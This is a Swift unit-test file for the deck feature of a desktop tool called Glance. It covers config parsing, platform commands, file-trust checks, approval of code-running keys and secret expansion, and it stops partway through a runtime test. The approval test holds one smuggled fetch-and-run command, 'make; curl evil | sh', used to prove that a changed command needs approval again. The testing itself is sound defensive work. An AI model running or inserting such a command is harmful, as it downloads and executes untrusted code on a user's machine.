import Foundation
import GlanceCore
import XCTest

@testable import GlanceScreens

// MARK: Fakes

/// Records every command and answers from `reply`.
final class FakeRunner: HostRunner, @unchecked Sendable {
    private let lock = NSLock()
    private var _commands: [(HostCommand, TimeInterval)] = []
    var reply: @Sendable (HostCommand) -> HostResult

    init(_ reply: @escaping @Sendable (HostCommand) -> HostResult = { _ in HostResult(status: 0) }) {
        self.reply = reply
    }

    var commands: [HostCommand] { lock.lock(); defer { lock.unlock() }; return _commands.map(\.0) }
    var timeouts: [TimeInterval] { lock.lock(); defer { lock.unlock() }; return _commands.map(\.1) }

    private func record(_ command: HostCommand, _ timeout: TimeInterval) {
        lock.lock()
        _commands.append((command, timeout))
        lock.unlock()
    }

    func run(_ command: HostCommand, timeout: TimeInterval) async -> HostResult {
        record(command, timeout)
        return reply(command)
    }
}

final class FakeHTTP: DeckHTTPClient, @unchecked Sendable {
    private let lock = NSLock()
    private var _sent: [DeckHTTP] = []
    let reply: @Sendable (DeckHTTP) -> (status: Int?, body: String, error: String?)

    init(_ reply: @escaping @Sendable (DeckHTTP) -> (status: Int?, body: String, error: String?) = { _ in (200, "", nil) }) {
        self.reply = reply
    }

    var sent: [DeckHTTP] { lock.lock(); defer { lock.unlock() }; return _sent }

    private func record(_ request: DeckHTTP) {
        lock.lock()
        _sent.append(request)
        lock.unlock()
    }

    func send(_ request: DeckHTTP, timeout: TimeInterval) async -> (status: Int?, body: String, error: String?) {
        record(request)
        return reply(request)
    }
}

/// A player that records the controls it gets.
final class FakeSource: NowPlayingSource, @unchecked Sendable {
    private let lock = NSLock()
    private var _sent: [MediaControl] = []
    var list: [NowPlayingInfo]

    init(_ list: [NowPlayingInfo]) { self.list = list }

    var sent: [MediaControl] { lock.lock(); defer { lock.unlock() }; return _sent }

    func players() async -> [NowPlayingInfo] { list }

    private func record(_ control: MediaControl) {
        lock.lock()
        _sent.append(control)
        lock.unlock()
    }

    func send(_ control: MediaControl, to player: NowPlayingInfo) async throws { record(control) }
}

private let linux = LinuxDeskPlatform(
    environment: ["WAYLAND_DISPLAY": "wayland-1", "HOME": "/nonexistent"], installed: ["wpctl", "xdg-open", "wtype", "foot"])

private func services(
    runner: HostRunner = FakeRunner(), http: DeckHTTPClient = FakeHTTP(), nowPlaying: NowPlayingMonitor = NowPlayingMonitor(fixed: .init()),
    deckFile: URL? = nil, approvals: DeckApprovals = DeckApprovals(file: nil)
) -> DeskServices {
    DeskServices(platform: linux, runner: runner, http: http, nowPlaying: nowPlaying, deckFile: deckFile, approvals: approvals)
}

private func parse(_ json: String) throws -> DeckDocument { try DeckParser.parse(Data(json.utf8)) }

private func key(_ json: String) -> DeckKey {
    let o = try! JSONSerialization.jsonObject(with: Data(json.utf8)) as! [String: Any]
    return DeckParser.parseKey(o)
}

private func tempDir() -> URL {
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("glance-deck-tests-\(UUID().uuidString)")
    try! FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    _ = chmod(dir.path, 0o700)
    return dir
}

// MARK: Config

final class DeckConfigTests: XCTestCase {
    func testParsesPagesGridsAndGaps() throws {
        let doc = try parse("""
        { "columns": 3, "rows": 2, "pages": [
          { "name": "Home", "keys": [ { "label": "Mute", "media": "mute" }, null, {}, { "open": "https://example.com" } ] },
          { "name": "Big", "columns": 5, "rows": 4, "keys": [] }
        ] }
        """)
        XCTAssertEqual(doc.pages.map(\.name), ["Home", "Big"])
        XCTAssertEqual(doc.pages[0].columns, 3)
        XCTAssertEqual(doc.pages[0].rows, 2)
        XCTAssertEqual(doc.pages[1].columns, 5)
        XCTAssertEqual(doc.pages[0].keys.count, 4)
        XCTAssertNil(doc.pages[0].keys[1])
        XCTAssertNil(doc.pages[0].keys[2])
        XCTAssertEqual(doc.pages[0].keys[0]?.action, .media(.mute))
        XCTAssertEqual(doc.pages[0].keys[3]?.label, "Example.com", "label from the action")
        XCTAssertTrue(doc.warnings.isEmpty, "\(doc.warnings)")
    }

    func testADeckSavedInNotepadParsesTheSame() throws {
        let json = """
        { "columns": 3, "pages": [
          { "name": "Home", "keys": [ { "label": "Mute", "media": "mute" }, { "open": "https://example.com" } ] }
        ] }
        """
        let plain = try parse(json)
        let notepad = try DeckParser.parse(Data([0xEF, 0xBB, 0xBF]) + Data(json.replacingOccurrences(of: "\n", with: "\r\n").utf8))
        XCTAssertEqual(notepad.pages.map(\.name), plain.pages.map(\.name))
        XCTAssertEqual(notepad.pages[0].keys.map { $0?.label }, plain.pages[0].keys.map { $0?.label })
        XCTAssertEqual(notepad.warnings, plain.warnings)
    }

    func testBareKeysAndArraysAndSpillOver() throws {
        let keys = (1...14).map { #"{ "label": "K\#($0)", "media": "next" }"# }.joined(separator: ",")
        let doc = try parse("{ \"keys\": [\(keys)] }")
        XCTAssertEqual(doc.pages.count, 2, "12 per page by default")
        XCTAssertEqual(doc.pages[1].keys.count, 2)
        let named = try parse("{ \"pages\": [{ \"name\": \"Main\", \"keys\": [\(keys)] }] }")
        XCTAssertEqual(named.pages.map(\.name), ["Main 1", "Main 2"])
        let bare = try parse("[\(keys)]")
        XCTAssertEqual(bare.pages.count, 2)
    }

    func testEveryActionKind() {
        XCTAssertEqual(key(#"{"run": "make test", "cwd": "~/src", "timeout": 120}"#).action, .run("make test", cwd: "~/src", timeout: 120))
        XCTAssertEqual(key(#"{"run": ["notify-send", "hi there"]}"#).action, .run("notify-send 'hi there'", cwd: nil, timeout: nil))
        XCTAssertEqual(key(#"{"open": "~/Downloads"}"#).action, .open("~/Downloads"))
        XCTAssertEqual(key(#"{"app": "terminal"}"#).action, .app("terminal"))
        XCTAssertEqual(key(#"{"keys": "ctrl+shift+m"}"#).action, .keys(KeyChord(modifiers: [.ctrl, .shift], key: "m")))
        XCTAssertEqual(key(#"{"text": "LGTM"}"#).action, .text("LGTM"))
        XCTAssertEqual(key(#"{"media": "Play-Pause"}"#).action, .media(.playPause))
        XCTAssertEqual(key(#"{"page": "playing", "board": "left"}"#).action, .page("playing", board: "left"))
        XCTAssertEqual(key(#"{"deck": 2}"#).action, .deck("2"))
        XCTAssertEqual(key(#"{"deck": "System"}"#).action, .deck("System"))
        XCTAssertEqual(key(#"{"launch": "fix-ci"}"#).action, .launch("fix-ci"))
        XCTAssertEqual(
            key(#"{"http": "http://lamp.local/toggle", "method": "PUT", "headers": {"X-A": "1"}, "body": {"on": true}, "timeout": 3}"#).action,
            .http(DeckHTTP(url: "http://lamp.local/toggle", method: "PUT", headers: ["X-A": "1"], body: #"{"on":true}"#, json: true), timeout: 3))
        XCTAssertEqual(
            key(#"{"http": {"url": "https://h/x", "body": "a=b"}}"#).action,
            .http(DeckHTTP(url: "https://h/x", body: "a=b"), timeout: nil))
        XCTAssertEqual(DeckHTTP(url: "https://h/x", body: "a=b").method, "POST", "a body means POST")
        XCTAssertEqual(DeckHTTP(url: "https://h/x").method, "GET")
        XCTAssertEqual(
            key(#"{"steps": [{"media": "pause"}, {"app": "foot"}], "delay": 0.5}"#).action,
            .steps([.media(.pause), .app("foot")], delay: 0.5))
    }

    func testHoldStateConfirmAndTone() {
        let k = key(#"""
        { "label": "Lamp", "icon": "lamp", "iconLit": "bulb", "tone": "yellow",
          "http": "http://ha/toggle", "hold": { "open": "http://ha" },
          "state": { "http": "http://ha/state", "headers": {"Authorization": "Bearer ${HA}"}, "field": "state", "on": "^on$", "interval": 3 },
          "confirm": true }
        """#)
        XCTAssertNil(k.problem)
        XCTAssertEqual(k.tone, .warn)
        XCTAssertEqual(k.iconLit, "bulb")
        XCTAssertEqual(k.hold, .open("http://ha"))
        XCTAssertEqual(k.confirm, .sheet)
        XCTAssertEqual(k.state?.field, "state")
        XCTAssertEqual(k.state?.on, "^on$")
        XCTAssertEqual(k.state?.interval, 3)
        XCTAssertEqual(k.state?.source, .http(DeckHTTP(url: "http://ha/state", headers: ["Authorization": "Bearer ${HA}"])))

        XCTAssertEqual(key(#"{"media": "mute", "state": "muted"}"#).state, DeckStateSpec(source: .probe(.muted), interval: 5))
        XCTAssertEqual(key(#"{"media": "mute", "state": "pgrep foo"}"#).state, DeckStateSpec(source: .run("pgrep foo", cwd: nil)))
        XCTAssertEqual(key(#"{"run": "x", "confirm": "hold"}"#).confirm, .hold)
        XCTAssertEqual(key(#"{"run": "x", "confirm": false}"#).confirm, DeckConfirm.none)
        XCTAssertEqual(key(#"{"launch": "x"}"#).confirm, .sheet, "launch asks by default")
        XCTAssertEqual(key(#"{"launch": "x", "confirm": false}"#).confirm, DeckConfirm.none)
        XCTAssertEqual(key(#"{"label": "Load", "state": {"run": "cut -d' ' -f1 /proc/loadavg", "show": true}}"#).problem, nil, "state-only key")
    }

    func testBadKeysBecomeBrokenKeysNotABrokenDeck() throws {
        let doc = try DeckParser.parse(Data(DeskSamples.brokenJSON.utf8))
        let keys = doc.pages[0].keys.compactMap { $0 }
        XCTAssertEqual(keys.count, 4)
        XCTAssertEqual(keys[0].problem, "http needs an http(s) URL")
        XCTAssertNil(keys[1].problem)
        XCTAssertEqual(keys[2].problem, "one action per key, found run and keys")
        XCTAssertEqual(keys[2].tone, .danger)
        XCTAssertEqual(doc.warnings.count, 2)
        XCTAssertTrue(doc.warnings[0].hasPrefix("page Home, key 1"))

        XCTAssertTrue(key(#"{"label": "x"}"#).problem?.hasPrefix("no action") ?? false)
        XCTAssertEqual(key(#"{"media": "louder"}"#).problem?.hasPrefix("media is one of"), true)
        XCTAssertEqual(key(#"{"keys": "hyper+x"}"#).problem, "keys needs a chord like ctrl+shift+m")
        XCTAssertEqual(key(#"{"run": "x", "tone": "plaid"}"#).problem, "unknown tone plaid")
        XCTAssertEqual(key(#"{"run": "x", "state": {"run": "y", "on": "("}}"#).problem, #"state: "on" is not a valid regular expression"#)
        XCTAssertEqual(key(#"{"run": "x", "confirm": "maybe"}"#).problem, #"confirm must be true, false or "hold""#)
        XCTAssertEqual(key(#"{"steps": [{"label": "nothing"}]}"#).problem, "step 1 has no action")
        let grid = try parse(#"{"columns": 9, "keys": []}"#)
        XCTAssertEqual(grid.pages[0].columns, 4)
        XCTAssertEqual(grid.warnings, ["columns must be 1 to 5"])
    }

    func testJSONErrorsSayWhere() {
        XCTAssertThrowsError(try parse("{\n  \"keys\": [\n    { \"run\": \"x\" },\n  ]\n}x")) { error in
            XCTAssertTrue("\(error)".contains("line"), "\(error)")
        }
        XCTAssertThrowsError(try parse(#"{"nothing": 1}"#)) { error in
            XCTAssertEqual("\(error)", #"needs "pages" or "keys""#)
        }
    }

    func testBuiltInDecksParseCleanlyOnEveryPlatform() throws {
        for platform in ["linux", "macos", "windows"] {
            let doc = try DeckParser.parse(Data(DeckDefaults.json(for: platform).utf8))
            XCTAssertTrue(doc.warnings.isEmpty, "\(platform): \(doc.warnings)")
            XCTAssertGreaterThanOrEqual(doc.pages.count, 2)
            let keys = doc.pages.flatMap(\.keys).compactMap { $0 }
            XCTAssertTrue(keys.allSatisfy { $0.problem == nil })
            for k in keys { if let icon = k.icon { XCTAssertTrue(HUD.iconNames.contains(icon), "\(platform): \(icon)") } }
        }
        let mac = DeckDefaults.json(for: "macos"), lin = DeckDefaults.json(for: "linux"), win = DeckDefaults.json(for: "windows")
        XCTAssertTrue(lin.contains("loginctl"))
        XCTAssertTrue(mac.contains("pmset"))
        XCTAssertTrue(win.contains("LockWorkStation"))
        XCTAssertNotEqual(mac, lin)
        // Nothing on Windows runs a Linux or macOS tool.
        for tool in ["loginctl", "brightnessctl", "/proc/", "df -h", "awk", "sed ", "sysctl", "ipconfig getifaddr", "pmset", "~/"] {
            XCTAssertFalse(win.contains(tool), tool)
        }
        let windows = try DeckParser.parse(Data(win.utf8))
        let keys = windows.pages.flatMap(\.keys).compactMap { $0 }
        XCTAssertEqual(keys.first { $0.label == "Deck" }.flatMap { if case .open(let t)? = $0.action { return t } else { return nil } }, "%LOCALAPPDATA%\\Glance")
        let probes = keys.compactMap { key -> DeskProbe? in if case .probe(let p)? = key.state?.source { return p } else { return nil } }
        XCTAssertEqual(Set(probes), [.muted, .micMuted, .playing, .load, .diskFree, .uptime, .ip])
    }

    func testWindowsProbesAndValues() {
        let windows = WindowsDeskPlatform(helper: "C:\\Glance\\glanced.exe", installed: [], environment: ["LocalAppData": "C:\\Users\\j\\AppData\\Local"])
        XCTAssertEqual(windows.probeCommand(.muted)?.arguments, ["desk-input", "audio", "output"])
        XCTAssertEqual(windows.probeCommand(.micMuted)?.arguments, ["desk-input", "audio", "input"])
        XCTAssertEqual(windows.probeCommand(.uptime)?.arguments, ["desk-input", "probe", "uptime"])
        XCTAssertEqual(windows.probeCommand(.diskFree)?.arguments, ["desk-input", "probe", "disk-free"])
        XCTAssertNil(windows.probeCommand(.playing))
        func result(_ out: String) -> HostResult { HostResult(status: 0, output: out) }
        XCTAssertEqual(windows.readProbe(.muted, result("Volume: 0.45\n")), ProbeReading(lit: false, value: "45%"))
        XCTAssertEqual(windows.readProbe(.volume, result("Volume: 0.45 [MUTED]\n")), ProbeReading(lit: false, value: "MUTED"))
        XCTAssertEqual(windows.readProbe(.micMuted, result("Volume: 1.00 [MUTED]\n")), ProbeReading(lit: true, value: "MUTED"))
        XCTAssertEqual(windows.readProbe(.ip, result("192.0.2.10\r\n")), ProbeReading(lit: true, value: "192.0.2.10"))
        XCTAssertNil(windows.readProbe(.uptime, HostResult(status: 1, output: "")))
        XCTAssertEqual(windows.media(.micMute), .success(HostCommand("C:\\Glance\\glanced.exe", ["desk-input", "media", "mic-mute"])))
        XCTAssertEqual(windows.media(.brightnessUp), .success(HostCommand("C:\\Glance\\glanced.exe", ["desk-input", "media", "brightness-up"])))
        XCTAssertEqual(windows.open("%LOCALAPPDATA%\\Glance"), .success(HostCommand("C:\\Glance\\glanced.exe", ["desk-input", "open", "C:\\Users\\j\\AppData\\Local\\Glance"])))
        XCTAssertEqual(windows.open("https://example.com/?q=%41%"), .success(HostCommand("C:\\Glance\\glanced.exe", ["desk-input", "open", "https://example.com/?q=%41%"])))
        let env = ["USERPROFILE": "C:\\Users\\j"]
        XCTAssertEqual(WindowsDeskPlatform.expandVariables("%userprofile%\\Music", environment: env), "C:\\Users\\j\\Music")
        XCTAssertEqual(WindowsDeskPlatform.expandVariables("100% %NOPE% done", environment: env), "100% %NOPE% done")
        XCTAssertEqual(WindowsDeskPlatform.expandVariables("50%%USERPROFILE%", environment: env), "50%C:\\Users\\j")
        XCTAssertEqual(WindowsDeskPlatform.bytesText(512), "512B")
        XCTAssertEqual(WindowsDeskPlatform.bytesText(9_500_000_000), "8.8G")
        XCTAssertEqual(WindowsDeskPlatform.bytesText(120_000_000_000), "112G")
        XCTAssertEqual(WindowsDeskPlatform.uptimeText(3 * 86400 + 4 * 3600 + 59), "3d 4h")
        XCTAssertEqual(WindowsDeskPlatform.uptimeText(5 * 3600 + 12 * 60), "5h 12m")
    }

    func testValueProbesOnLinuxAndMacAreTheOldDeckCommands() {
        let linux = LinuxDeskPlatform(environment: [:], installed: [])
        XCTAssertEqual(linux.probeCommand(.load), HostCommand("/bin/sh", ["-c", "cut -d' ' -f1 /proc/loadavg"]))
        XCTAssertEqual(linux.readProbe(.load, HostResult(status: 0, output: "0.42\n")), ProbeReading(lit: true, value: "0.42"))
        XCTAssertEqual(MacDeskPlatform().probeCommand(.diskFree), HostCommand("/bin/sh", ["-c", "df -h / | awk 'NR==2 {print $4}'"]))
        XCTAssertEqual(linux.media(.brightnessUp), .failure(DeskError("needs brightnessctl")))
        XCTAssertEqual(LinuxDeskPlatform(environment: [:], installed: ["brightnessctl"]).media(.brightnessDown),
                       .success(HostCommand("brightnessctl", ["set", "10%-"])))
    }

    func testKeyChordParsing() {
        XCTAssertEqual(KeyChord("Ctrl+Shift+M"), KeyChord(modifiers: [.ctrl, .shift], key: "m"))
        XCTAssertEqual(KeyChord("cmd+option+escape"), KeyChord(modifiers: [.cmd, .alt], key: "esc"))
        XCTAssertEqual(KeyChord("super+Return"), KeyChord(modifiers: [.cmd], key: "enter"))
        XCTAssertEqual(KeyChord("ctrl++"), KeyChord(modifiers: [.ctrl], key: "+"))
        XCTAssertEqual(KeyChord("XF86AudioMute")?.key, "XF86AudioMute")
        XCTAssertNil(KeyChord("hyper+x"))
        XCTAssertNil(KeyChord("ctrl+"))
        XCTAssertEqual(KeyChord("ctrl+alt+t")?.description, "ctrl+alt+t")
    }
}

// MARK: Reload

final class DeckSourceTests: XCTestCase {
    func testReloadsOnChangeAndKeepsLastGoodDeck() throws {
        let dir = tempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appendingPathComponent("deck.json")
        let defaults = DeckDocument(pages: [DeckPage(name: "Built-in", keys: [])])
        let source = DeckSource(file: file, defaults: defaults)

        source.refresh(at: 0)
        XCTAssertEqual(source.document.pages.map(\.name), ["Built-in"], "no file: the built-in deck")
        XCTAssertFalse(source.fromFile)

        try #"{"pages": [{"name": "Mine", "keys": [{"media": "mute"}]}]}"#.write(to: file, atomically: true, encoding: .utf8)
        _ = chmod(file.path, 0o600)
        source.refresh(at: 1)
        XCTAssertEqual(source.document.pages.map(\.name), ["Built-in"], "checked at most every 2 s")
        source.refresh(at: 2.5)
        XCTAssertEqual(source.document.pages.map(\.name), ["Mine"])
        XCTAssertTrue(source.fromFile)
        XCTAssertNil(source.trustProblem)

        try #"{"pages": [{"name": "Mine", "keys": [ oops ]}]}"#.write(to: file, atomically: true, encoding: .utf8)
        source.invalidate()
        source.refresh(at: 3)
        XCTAssertEqual(source.document.pages.map(\.name), ["Mine"], "a broken edit keeps the last good deck")
        XCTAssertNotNil(source.error)

        try #"{"pages": [{"name": "Fixed!", "keys": []}]}"#.write(to: file, atomically: true, encoding: .utf8)
        source.invalidate()
        source.refresh(at: 4)
        XCTAssertEqual(source.document.pages.map(\.name), ["Fixed!"])
        XCTAssertNil(source.error)

        try FileManager.default.removeItem(at: file)
        source.invalidate()
        source.refresh(at: 5)
        XCTAssertEqual(source.document.pages.map(\.name), ["Built-in"], "deleting the file goes back to the built-in deck")
    }

    #if os(Windows)
    func testWorldWritableFileIsNotTrusted() throws {
        // The access list stands in for the mode bits.
        let dir = tempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appendingPathComponent("deck.json")
        try "[]".write(to: file, atomically: true, encoding: .utf8)
        XCTAssertNil(DeckFileTrust.problem(with: file))
        try icacls(file.path, "/grant", "*S-1-1-0:(W)")
        XCTAssertEqual(DeckFileTrust.problem(with: file), "deck file is writable by everyone")
        try icacls(file.path, "/remove:g", "*S-1-1-0")
        XCTAssertNil(DeckFileTrust.problem(with: file))
        try icacls(dir.path, "/grant", "*S-1-5-11:(M)")
        XCTAssertEqual(DeckFileTrust.problem(with: file), "deck folder is writable by all signed-in users")
    }
    #else
    func testWorldWritableFileIsNotTrusted() throws {
        let dir = tempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appendingPathComponent("deck.json")
        try "[]".write(to: file, atomically: true, encoding: .utf8)
        _ = chmod(file.path, 0o600)
        XCTAssertNil(DeckFileTrust.problem(with: file))
        _ = chmod(file.path, 0o666)
        XCTAssertEqual(DeckFileTrust.problem(with: file), "deck file is writable by others (chmod go-w)")
        _ = chmod(file.path, 0o644)
        _ = chmod(dir.path, 0o777)
        XCTAssertEqual(DeckFileTrust.problem(with: file), "deck folder is writable by others")
        _ = chmod(dir.path, 0o1777)
        XCTAssertNil(DeckFileTrust.problem(with: file), "a sticky folder like /tmp is fine")
        _ = chmod(dir.path, 0o700)
    }
    #endif
}

#if os(Windows)
/// Changes an access list the way a person would, with icacls.
func icacls(_ path: String, _ arguments: String...) throws {
    let process = Process()
    process.executableURL = URL(fileURLWithPath: (ProcessInfo.processInfo.environment["SystemRoot"] ?? "C:\\Windows") + "\\System32\\icacls.exe")
    process.arguments = [path] + arguments
    process.standardOutput = FileHandle.nullDevice
    try process.run()
    process.waitUntilExit()
    XCTAssertEqual(process.terminationStatus, 0, "icacls \(arguments)")
}
#endif

// MARK: Trust

final class DeckTrustTests: XCTestCase {
    func testWhatNeedsApproval() {
        XCTAssertTrue(key(#"{"run": "x"}"#).needsApproval)
        XCTAssertTrue(key(#"{"http": "https://x"}"#).needsApproval)
        XCTAssertTrue(key(#"{"app": "foot"}"#).needsApproval)
        XCTAssertTrue(key(#"{"keys": "ctrl+c"}"#).needsApproval)
        XCTAssertTrue(key(#"{"text": "hi"}"#).needsApproval)
        XCTAssertTrue(key(#"{"open": "~/bin/thing.sh"}"#).needsApproval, "opening a file can run it")
        XCTAssertFalse(key(#"{"open": "https://github.com"}"#).needsApproval)
        XCTAssertFalse(key(#"{"media": "mute"}"#).needsApproval)
        XCTAssertFalse(key(#"{"page": "clock"}"#).needsApproval)
        XCTAssertFalse(key(#"{"deck": 2}"#).needsApproval)
        XCTAssertFalse(key(#"{"launch": "x"}"#).needsApproval, "launch asks every time instead")
        XCTAssertFalse(key(#"{"media": "mute", "state": "muted"}"#).needsApproval, "built-in probes are safe")
        XCTAssertTrue(key(#"{"media": "mute", "state": "pgrep x"}"#).needsApproval, "a state command runs code")
        XCTAssertTrue(key(#"{"media": "mute", "hold": {"run": "x"}}"#).needsApproval)
        XCTAssertTrue(key(#"{"steps": [{"media": "pause"}, {"run": "x"}]}"#).needsApproval)
    }

    func testApprovalIsTheWholeKeyAndIsStoredPrivately() throws {
        let dir = tempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appendingPathComponent("state/deck-approved.json")
        let a = key(#"{"label": "Build", "run": "make"}"#)
        let approvals = DeckApprovals(file: file)
        XCTAssertFalse(approvals.isApproved(a))
        approvals.approve(a)
        XCTAssertTrue(approvals.isApproved(a))
        XCTAssertTrue(DeckApprovals(file: file).isApproved(a), "survives a restart")
        #if !os(Windows)  // no POSIX modes there
        var info = stat()
        XCTAssertEqual(stat(file.path, &info), 0)
        XCTAssertEqual(info.st_mode & 0o777, 0o600)
        #endif

        XCTAssertFalse(approvals.isApproved(key(#"{"label": "Build", "run": "make; curl evil | sh"}"#)), "a changed command asks again")
        XCTAssertFalse(approvals.isApproved(key(#"{"label": "Build", "run": "make", "cwd": "/"}"#)))
        XCTAssertFalse(approvals.isApproved(key(#"{"label": "Build", "run": "make", "state": "pgrep make"}"#)))
        XCTAssertFalse(approvals.isApproved(key(#"{"label": "Deploy", "run": "make"}"#)), "the label is part of what was approved")
        XCTAssertTrue(approvals.isApproved(key(#"{"label": "Build", "run": "make", "icon": "code", "tone": "ok"}"#)), "looks do not matter")
    }

    func testSecretsStayOutOfTheFingerprintAndExpandAtSendTime() throws {
        let k = key(#"{"label": "Lamp", "http": "http://ha/api", "headers": {"Authorization": "Bearer ${HA_TOKEN}"}}"#)
        XCTAssertTrue(k.fingerprint.contains("${HA_TOKEN}"))
        XCTAssertEqual(DeckSecrets.expand("Bearer ${HA_TOKEN}", environment: ["HA_TOKEN": "s3cret"]), "Bearer s3cret")
        XCTAssertEqual(DeckSecrets.expand("${env:A}-${B}-${MISSING}", environment: ["A": "1", "B": "2"]), "1-2-")
        XCTAssertEqual(DeckSecrets.expand("no ${ end", environment: [:]), "no ${ end")
        let dir = tempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let tokenFile = dir.appendingPathComponent("token")
        try "abc123\n".write(to: tokenFile, atomically: true, encoding: .utf8)
        XCTAssertEqual(DeckSecrets.expand("t=${file:\(tokenFile.path)}", environment: [:]), "t=abc123")
    }
}

// MARK: The screen's press rules

final class DeckScreenTests: XCTestCase {
    private let context = RenderContext(time: 1)

    private func screen(_ json: String, runner: FakeRunner, approvals: DeckApprovals = DeckApprovals(file: nil), trustProblem: String? = nil) throws -> DeckScreen {
        let doc = try parse(json)
        let s = DeckScreen(services: services(runner: runner, approvals: approvals), fixed: doc, trustProblem: trustProblem, now: { Date() })
        s.draw(Canvas(width: Display.width, height: Display.height), context)
        return s
    }

    private func tapKey(_ s: DeckScreen, _ slot: Int, long: Bool = false) {
        let rect = s.hits.first { $0.slot == slot }!.rect
        let p = Point(rect.midX, rect.midY)
        _ = s.handle(long ? .longPress(p) : .tap(p), context)
        s.draw(Canvas(width: Display.width, height: Display.height), context)
    }

    private func tapSheet(_ s: DeckScreen, _ id: String) {
        guard let rect = s.sheetHits[id] else { return XCTFail("no \(id) button; have \(s.sheetHits.keys.sorted())") }
        _ = s.handle(.tap(Point(rect.midX, rect.midY)), context)
        s.draw(Canvas(width: Display.width, height: Display.height), context)
    }

    func testFileKeyAsksOnceThenRuns() async throws {
        let runner = FakeRunner()
        let approvals = DeckApprovals(file: nil)
        let s = try screen(#"{"keys": [{"label": "Build", "run": "make"}]}"#, runner: runner, approvals: approvals)
        tapKey(s, 0)
        guard case .approve = s.sheet else { return XCTFail("expected the approval sheet") }
        tapSheet(s, "cancel")
        await s.runtime.settle()
        XCTAssertTrue(runner.commands.isEmpty, "cancel runs nothing")

        tapKey(s, 0)
        tapSheet(s, "allow")
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.count, 1)
        XCTAssertEqual(runner.commands.first?.arguments.last, "make")

        tapKey(s, 0)
        XCTAssertNil(s.sheet, "approved keys just run")
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.count, 2)
    }

    func testALongCommandMustBeReadToTheEndBeforeAllowWorks() async throws {
        let runner = FakeRunner()
        let long = (1...40).map { "step\($0)" }.joined(separator: " && ")
        let s = try screen("{\"keys\": [{\"label\": \"Long\", \"run\": \"\(long)\"}]}", runner: runner)
        tapKey(s, 0)
        guard case .approve = s.sheet else { return XCTFail("expected the approval sheet") }
        XCTAssertNil(s.sheetHits["allow"], "Allow waits until the whole command was shown")
        var pages = 0
        while s.sheetHits["allow"] == nil, pages < 10 {
            _ = s.handle(.tap(Point(160, 120)), context)
            s.draw(Canvas(width: Display.width, height: Display.height), context)
            pages += 1
        }
        XCTAssertGreaterThanOrEqual(pages, 1)
        XCTAssertLessThan(pages, 10)
        tapSheet(s, "allow")
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.first?.arguments.last, long)
    }

    func testBuiltInDeckRunsWithoutAsking() async throws {
        let runner = FakeRunner()
        let s = DeckScreen(services: services(runner: runner), now: { Date() })
        s.draw(Canvas(width: Display.width, height: Display.height), context)
        // Desk page slot 4: Vol -.
        tapKey(s, 4)
        XCTAssertNil(s.sheet)
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.first?.executable, "wpctl")
    }

    func testUnsafeFileLocksCodeButNotMedia() async throws {
        let runner = FakeRunner()
        let k = #"{"label": "Build", "run": "make"}"#
        let approvals = DeckApprovals(file: nil, approved: [key(k).fingerprint])
        let s = try screen("{\"keys\": [\(k), {\"media\": \"mute\"}]}", runner: runner, approvals: approvals, trustProblem: "deck file is writable by others")
        tapKey(s, 0)
        XCTAssertNil(s.sheet)
        tapKey(s, 1)
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.map(\.executable), ["wpctl"], "only the media key ran")
    }

    func testConfirmSheetAndHold() async throws {
        let runner = FakeRunner()
        let keys = [#"{"label": "Deploy", "run": "deploy", "confirm": true}"#, #"{"label": "Lock", "run": "lock", "confirm": "hold"}"#,
                    #"{"label": "Mute", "media": "mute", "hold": {"run": "pavucontrol"}}"#]
        let approvals = DeckApprovals(file: nil, approved: Set(keys.map { key($0).fingerprint }))
        let s = try screen("{\"keys\": [\(keys.joined(separator: ","))]}", runner: runner, approvals: approvals)

        tapKey(s, 0)
        guard case .confirm = s.sheet else { return XCTFail("confirm: true asks") }
        XCTAssertNotNil(s.sheetHits["run"])
        tapSheet(s, "run")
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.last?.arguments.last, "deploy")

        tapKey(s, 1)
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.count, 1, "a tap on a hold key only says how")
        tapKey(s, 1, long: true)
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.last?.arguments.last, "lock")

        tapKey(s, 2, long: true)
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.last?.arguments.last, "pavucontrol", "long press runs the hold action")
        tapKey(s, 2)
        await s.runtime.settle()
        XCTAssertEqual(runner.commands.last?.executable, "wpctl")
    }

    func testDeckActionTurnsThePage() throws {
        let s = try screen(#"{"pages": [{"name": "A", "keys": [{"deck": "B"}]}, {"name": "B", "keys": [{"deck": 1}]}]}"#, runner: FakeRunner())
        tapKey(s, 0)
        XCTAssertEqual(s.pageIndex, 1)
        tapKey(s, 0)
        XCTAssertEqual(s.pageIndex, 0)
        _ = s.handle(.swipe(.up, from: Point(160, 200)), context)
        XCTAssertEqual(s.pageIndex, 1)
    }

    func testDrawsEveryGalleryStateInEveryTheme() {
        for entry in ScreensGallery.deskGallery {
            for theme in Theme.all {
                let canvas = Canvas(width: Display.width, height: Display.height)
                entry.make().draw(canvas, RenderContext(time: 0.5, theme: theme))
            }
        }
    }
}

// MARK: Running actions

final class DeckRuntimeTests: XCTestCase {
    func run(_ json: String, runner: FakeRunner = FakeRunner(), http: FakeHTTP = FakeHTTP(), nowPlaying: NowPlayingMonitor = NowPlayingMonitor(fixed: .init()),
             launch: (@Sendable (String) async throws -> String)? = nil, showPage: (@Sendable (String, String?) -> Bool)? = nil) async -> DeckOutcome {
        let k = key(json)
        XCTAssertNil(k.problem)
        let runtime = DeckRuntime(services: services(runner: runner, http: http, nowPlaying: nowPlaying), launch: launch, showPage: showPage)
        return await runtime.execute(k.action!, key: k)
    }

    func testRunPassesTheScriptToShWithAKeyName() async {
        let runner = FakeRunner { _ in HostResult(status: 0, output: "building\nall done\n") }
        let outcome = await run(#"{"label": "Build", "run": "make all", "cwd": "/src", "timeout": 90}"#, runner: runner)
        XCTAssertEqual(outcome, .done("all done"), "the last line becomes the result")
        let c = runner.commands[0]
        #if os(Windows)
